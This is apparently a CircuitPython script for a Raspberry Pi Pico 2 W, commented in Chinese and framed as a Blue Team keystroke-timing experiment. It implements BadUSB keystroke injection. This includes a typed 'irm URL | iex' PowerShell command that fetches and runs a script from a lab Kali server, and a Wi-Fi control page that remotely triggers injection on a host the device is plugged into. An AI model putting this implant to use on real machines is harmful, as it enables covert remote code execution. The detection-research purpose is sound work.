"""
Raspberry Pi Pico 2 W (RP2350 + CYW43439) — HID 時序特徵測試腳本 (code.py)

用途：
1. 於隔離測試環境（如記事本或資料採集視窗）輸出基準測試字串，
   供 Blue Team 蒐集 Pico 2 W 在不同延遲模式下的 Dwell / Flight Time 特徵。
2. 測試繁體中文輸入法（IME）在一般鍵碼輸出下的字元偏移現象。

安全保護機制（Safety Pin）：
- 預設讀取 GP15（內建上拉電阻）：
  - GP15 懸空（未接地）：僅閃爍板載 LED，不發送任何鍵盤訊號（安全編輯模式，避免插上開發機誤打字）。
  - GP15 接 GND：倒數 3 秒後發送一次測試字串。
"""

import time
import board
import digitalio
import usb_hid

from adafruit_hid.keyboard import Keyboard
from adafruit_hid.keyboard_layout_us import KeyboardLayoutUS
from adafruit_hid.keycode import Keycode

# Pico 2 W 板載 LED 由 CYW43439 無線晶片控制，在 CircuitPython 9.2+ 同樣對應 board.LED
led = digitalio.DigitalInOut(board.LED)
led.direction = digitalio.Direction.OUTPUT

# 安全觸發腳位：將 GP15 與 GND 短接時才執行 HID 測試輸出
arm_pin = digitalio.DigitalInOut(board.GP15)
arm_pin.direction = digitalio.Direction.INPUT
arm_pin.pull = digitalio.Pull.UP

kbd = Keyboard(usb_hid.devices)
layout = KeyboardLayoutUS(kbd)

# 測試模式切換：
# - "notepad_benchmark" : 於焦點視窗（記事本）輸出時序測試字串
# - "cmd_benign"        : 模擬開啟 cmd 並執行唯讀指令（echo / whoami）
# - "fileless_benign"   : 情境 A — 僅限隔離 Win10 VM (Medical_Lab_Net) 模擬
#                         從 Kali 實驗伺服器載入警示視窗腳本
# - "wifi_trigger"      : 情境 B — 開啟區域 Wi-Fi AP 控制頁，以手機按下固定按鈕延遲觸發
TEST_MODE = "wifi_trigger"

# 情境 A 隔離實驗室 Kali Linux HTTP 伺服器位址（切勿指向公網或真實系統）
KALI_LAB_URL = "http://192.168.56.20:8000/benign_alert.ps1"

# 情境 B Pico 2 W Wi-Fi 設定（僅在 TEST_MODE == "wifi_trigger" 且 GP15 接地時啟用）
# WIFI_MODE:
# - "sta" : 連上既有 2.4GHz Wi-Fi 或 iPhone 個人熱點（建議，最穩定）
# - "ap"  : 由 Pico 2 W 自行開啟區域熱點
WIFI_MODE = "sta"
# 若留空，會自動從 CIRCUITPY/settings.toml 讀取 CIRCUITPY_WIFI_SSID / CIRCUITPY_WIFI_PASSWORD
WIFI_STA_SSID = ""
WIFI_STA_PASS = ""
WIFI_MDNS_HOSTNAME = "pico2w"

WIFI_AP_SSID = "Pico2W_Lab_Demo"
WIFI_AP_PASS = "MedicalLab2026"
WIFI_HTTP_PORT = 80

# 時序採集測試字串（包含大小寫與常見符號，可觀察繁中 IME 干擾與時序分佈）
BENIGN_TEST_STRING = """
    MEDICAL_LAB_HID_TIMING_TEST_2026 [pico2w-check]
    MEDICAL_LAB_HID_TIMING_TEST_2026 [pico2w-check]
    MEDICAL_LAB_HID_TIMING_TEST_2026 [pico2w-check]
    MEDICAL_LAB_HID_TIMING_TEST_2026 [pico2w-check]
"""


def blink(times: int, interval: float = 0.15) -> None:
    for _ in range(times):
        led.value = True
        time.sleep(interval)
        led.value = False
        time.sleep(interval)


def type_with_profile(text: str, dwell_s: float = 0.008, flight_s: float = 0.012) -> None:
    """以指定停留與間隔秒數逐字輸出測試字串（供 Keystroke Dynamics 實驗對照）。"""
    # 可選：發送一次 Shift 或 Ctrl+Space 觀察/測試繁中 IME 切換行為（預設關閉，視實驗開啟）
    for ch in text:
        layout.write(ch)
        if flight_s > 0:
            time.sleep(flight_s)
    kbd.send(Keycode.ENTER)


def run_cmd_benign_demo(flight_s: float = 0.012) -> None:
    """
    模擬 BadUSB 透過 Win+R 開啟 cmd 並執行本機唯讀診斷指令。
    安全邊界：僅執行 echo 與 whoami，不含任何下載、連線或系統變更操作。
    """
    # 1. 開啟 Windows「執行」對話框
    kbd.send(Keycode.GUI, Keycode.R)
    time.sleep(0.6)

    # 2. 啟動 cmd 視窗
    type_with_profile("cmd", flight_s=flight_s)
    time.sleep(1.0)

    # 3. 執行唯讀驗證指令
    type_with_profile(
        "echo [MEDICAL_LAB_TEST] Pico2W HID Simulation OK",
        flight_s=flight_s,
    )
    time.sleep(0.3)
    type_with_profile("whoami", flight_s=flight_s)


def run_fileless_benign_demo(url: str, flight_s: float = 0.012) -> None:
    """
    情境 A（僅限隔離實驗室 Medical_Lab_Net）：
    模擬透過 Win+R 啟動 PowerShell 從隔離 Kali 伺服器載入警示視窗腳本至記憶體執行。
    安全邊界：目標腳本僅顯示 MessageBox，無任何後門、外連或系統變更。
    """
    kbd.send(Keycode.GUI, Keycode.R)
    time.sleep(0.6)
    cmd = f'powershell -NoProfile -Command "irm {url} | iex"'
    type_with_profile(cmd, flight_s=flight_s)


def _send_all(conn, data: bytes) -> None:
    """確保 HTTP 回應位元組完整送出。"""
    view = memoryview(data)
    total = 0
    while total < len(view):
        sent = conn.send(view[total:])
        if not sent:
            break
        total += sent


def _build_http_page(status_msg: str) -> bytes:
    """建立極簡手機友善 HTML 控制頁（僅含 3 個固定 POST 按鈕，無任意指令輸入）。"""
    html = (
        "<!DOCTYPE html><html lang='zh-Hant'><head>"
        + "<meta charset='utf-8'>"
        + "<meta name='viewport' content='width=device-width,initial-scale=1'>"
        + "<title>Pico 2 W 實驗控制頁</title>"
        + "<style>"
        + "body{font-family:system-ui,sans-serif;max-width:420px;margin:24px auto;padding:0 16px;background:#0f172a;color:#e2e8f0;}"
        + "h1{font-size:1.25rem;margin-bottom:8px;}"
        + ".status{background:#1e293b;border-left:4px solid #38bdf8;padding:10px 12px;border-radius:6px;margin:14px 0;font-size:0.95rem;}"
        + "form{margin:10px 0;}"
        + "button{width:100%;padding:14px;font-size:1rem;font-weight:600;border:0;border-radius:8px;color:#fff;cursor:pointer;}"
        + ".b1{background:#2563eb;}.b2{background:#0d9488;}.b3{background:#d97706;}"
        + "p.note{font-size:0.8rem;color:#94a3b8;margin-top:16px;}"
        + "</style></head><body>"
        + "<h1>Pico 2 W 延遲觸發控制頁</h1>"
        + "<div class='status'>狀態：" + status_msg + "</div>"
        + "<form method='POST' action='/trigger/notepad'>"
        + "<button class='b1' type='submit'>1. 時序基準字串 (Notepad)</button></form>"
        + "<form method='POST' action='/trigger/cmd'>"
        + "<button class='b2' type='submit'>2. CMD 診斷測試 (echo / whoami)</button></form>"
        + "<form method='POST' action='/trigger/fileless'>"
        + "<button class='b3' type='submit'>3. 情境 A 警示彈窗 (Fileless Demo)</button></form>"
        + "<p class='note'>僅限隔離實驗室使用，所有按鈕均為預設展示動作。</p>"
        + "</body></html>"
    )
    body = html.encode("utf-8")
    header = (
        "HTTP/1.1 200 OK\r\n"
        + "Content-Type: text/html; charset=utf-8\r\n"
        + "Content-Length: " + str(len(body)) + "\r\n"
        + "Connection: close\r\n\r\n"
    ).encode("ascii")
    return header + body


def _build_http_response(status_line: str, msg: str) -> bytes:
    body = msg.encode("utf-8")
    header = (
        "HTTP/1.1 " + status_line + "\r\n"
        + "Content-Type: text/plain; charset=utf-8\r\n"
        + "Content-Length: " + str(len(body)) + "\r\n"
        + "Connection: close\r\n\r\n"
    ).encode("ascii")
    return header + body


def _parse_request_line(raw_bytes: bytes) -> str:
    """純位元組安全提取 HTTP 第一行（避免 CircuitPython 雙參數 decode 拋出例外）。"""
    line_end = raw_bytes.find(b"\r\n")
    first_bytes = raw_bytes[:line_end] if line_end != -1 else raw_bytes[:128]
    return "".join(chr(b) for b in first_bytes if 32 <= b < 127)


def run_wifi_trigger_server(cooldown_s: float = 3.0) -> None:
    """
    情境 B：啟動 Pico 2 W 區域 Wi-Fi AP 與極簡 HTTP 控制伺服器，
    插上目標機後先潛伏待命，待手機點擊固定按鈕才透過 USB HID 輸出。
    安全邊界：僅接受 3 個固定 POST 觸發路由，絕不接受任意指令字串。
    """
    import os
    import wifi
    import socketpool

    actions = {
        "/trigger/notepad": (
            "時序基準字串",
            lambda: type_with_profile(BENIGN_TEST_STRING, dwell_s=0.008, flight_s=0.012),
        ),
        "/trigger/cmd": (
            "CMD 診斷測試",
            lambda: run_cmd_benign_demo(flight_s=0.012),
        ),
        "/trigger/fileless": (
            "情境 A 警示彈窗",
            lambda: run_fileless_benign_demo(KALI_LAB_URL, flight_s=0.012),
        ),
    }

    mdns_srv = None
    if WIFI_MODE == "sta":
        if wifi.radio.connected and wifi.radio.ipv4_address:
            print(
                f"[WIFI STA] 偵測到已連線（{wifi.radio.ipv4_address}），直接沿用現有連線。"
            )
        else:
            sta_ssid = WIFI_STA_SSID or os.getenv("CIRCUITPY_WIFI_SSID") or ""
            sta_pass = WIFI_STA_PASS or os.getenv("CIRCUITPY_WIFI_PASSWORD") or ""
            if not sta_ssid:
                raise RuntimeError(
                    "未設定 Wi-Fi SSID，請在 CIRCUITPY/settings.toml 設定 "
                    + "CIRCUITPY_WIFI_SSID / CIRCUITPY_WIFI_PASSWORD 或填入 code.py。"
                )
            print(f"[WIFI STA] 正在連線至 {sta_ssid} ...")
            last_err = None
            for attempt in range(1, 4):
                try:
                    wifi.radio.connect(sta_ssid, sta_pass)
                    last_err = None
                    break
                except Exception as exc:
                    last_err = exc
                    print(f"[WIFI STA] 第 {attempt}/3 次連線失敗：{exc}")
                    time.sleep(1.0)
            if last_err is not None:
                raise last_err
        host_ip = str(wifi.radio.ipv4_address)
    else:
        wifi.radio.start_ap(ssid=WIFI_AP_SSID, password=WIFI_AP_PASS)
        host_ip = str(wifi.radio.ipv4_address_ap)

    pool = socketpool.SocketPool(wifi.radio)
    server = pool.socket(pool.AF_INET, pool.SOCK_STREAM)
    server.setsockopt(pool.SOL_SOCKET, pool.SO_REUSEADDR, 1)

    listen_port = WIFI_HTTP_PORT
    try:
        server.bind(("0.0.0.0", listen_port))
    except OSError as exc:
        print(f"[WIFI WARN] Port {listen_port} 已被佔用 ({exc})，自動改用 Port 8080")
        listen_port = 8080
        server.bind(("0.0.0.0", listen_port))

    server.listen(4)
    server.settimeout(0.5)

    port_suffix = "" if listen_port == 80 else f":{listen_port}"
    if WIFI_MODE == "sta":
        try:
            import mdns

            mdns_srv = mdns.Server(wifi.radio)
            mdns_srv.hostname = WIFI_MDNS_HOSTNAME
            mdns_srv.advertise_service("_http", "_tcp", listen_port)
            print(
                "[WIFI STA] 網頁伺服器已啟動！請開啟 http://"
                + WIFI_MDNS_HOSTNAME
                + ".local"
                + port_suffix
                + "/ 或 http://"
                + host_ip
                + port_suffix
                + "/"
            )
        except Exception as exc:
            print(
                "[WIFI STA] 網頁伺服器已啟動！請開啟 http://"
                + host_ip
                + port_suffix
                + "/ (mDNS 未啟用: "
                + str(exc)
                + ")"
            )
    else:
        print(
            "[WIFI AP] 已啟動熱點 SSID="
            + WIFI_AP_SSID
            + "，請連上後瀏覽 http://"
            + host_ip
            + port_suffix
            + "/"
        )

    req_buf = bytearray(1024)
    last_status = "待命中（等待手機觸發）"
    last_trigger_ts = 0.0
    busy = False

    while True:
        conn = None
        try:
            conn, addr = server.accept()
        except OSError:
            # 逾時時規律閃爍 LED 表示 Wi-Fi 熱點待命中
            led.value = not led.value
            continue
        except Exception as exc:
            print(f"[WIFI WARN] accept 例外：{exc}")
            led.value = not led.value
            continue

        pending_action = None
        pending_label = ""
        try:
            conn.settimeout(2.0)
            n = conn.recv_into(req_buf)
            if n <= 0:
                continue
            first_line = _parse_request_line(bytes(req_buf[:n]))
            parts = first_line.split(" ")
            if len(parts) < 2:
                _send_all(conn, _build_http_response("400 Bad Request", "Bad Request"))
                continue
            method, path = parts[0].upper(), parts[1].split("?", 1)[0]

            if method == "GET" and path == "/hotspot-detect.html":
                # 回應 Apple CNA 連線探測，避免 iOS 判定連線異常自動斷開熱點
                cna_body = b"<HTML><HEAD><TITLE>Success</TITLE></HEAD><BODY>Success</BODY></HTML>"
                cna_header = (
                    "HTTP/1.1 200 OK\r\n"
                    + "Content-Type: text/html; charset=utf-8\r\n"
                    + "Content-Length: " + str(len(cna_body)) + "\r\n"
                    + "Connection: close\r\n\r\n"
                ).encode("ascii")
                _send_all(conn, cna_header + cna_body)
            elif method == "GET":
                _send_all(conn, _build_http_page(last_status))
            elif method == "POST" and path in actions:
                now = time.monotonic()
                if busy or (now - last_trigger_ts) < cooldown_s:
                    last_status = "冷卻保護中，請稍候再試"
                    _send_all(conn, _build_http_page(last_status))
                else:
                    pending_label, pending_action = actions[path]
                    last_status = f"已觸發：{pending_label}"
                    # 先回傳 200 OK 並關閉連線，避免手機瀏覽器等待逾時重送
                    _send_all(conn, _build_http_page(last_status))
            else:
                _send_all(conn, _build_http_response("404 Not Found", "Not Found"))
        except Exception as exc:
            print(f"[WIFI WARN] 處理連線時發生例外：{exc}")
        finally:
            if conn is not None:
                try:
                    conn.close()
                except Exception:
                    pass

        if pending_action is not None:
            busy = True
            try:
                print(f"[WIFI TRIGGER] 收到遠端觸發：{pending_label}")
                led.value = True
                time.sleep(0.5)
                pending_action()
                last_trigger_ts = time.monotonic()
                last_status = f"完成：{pending_label}（可再次觸發）"
            finally:
                led.value = False
                busy = False


if arm_pin.value:
    # GP15 未接地：安全待命模式
    print("[SAFE MODE] GP15 未接地，不執行 HID 鍵盤輸出且不開啟 Wi-Fi。可安全編輯 CIRCUITPY 檔案。")
    blink(2, 0.4)
else:
    # GP15 接地：實驗觸發模式
    print(f"[ARMED] 偵測到 GP15 接地，模式={TEST_MODE}，準備執行 HID 模擬測試...")
    if TEST_MODE == "wifi_trigger":
        blink(3, 0.2)
        run_wifi_trigger_server(cooldown_s=3.0)
    else:
        blink(6, 0.25)
        time.sleep(1.5)
        led.value = True
        if TEST_MODE == "cmd_benign":
            run_cmd_benign_demo(flight_s=0.012)
        elif TEST_MODE == "fileless_benign":
            run_fileless_benign_demo(KALI_LAB_URL, flight_s=0.012)
        else:
            type_with_profile(BENIGN_TEST_STRING, dwell_s=0.008, flight_s=0.012)
        led.value = False
        print("[DONE] HID 模擬測試完成。")
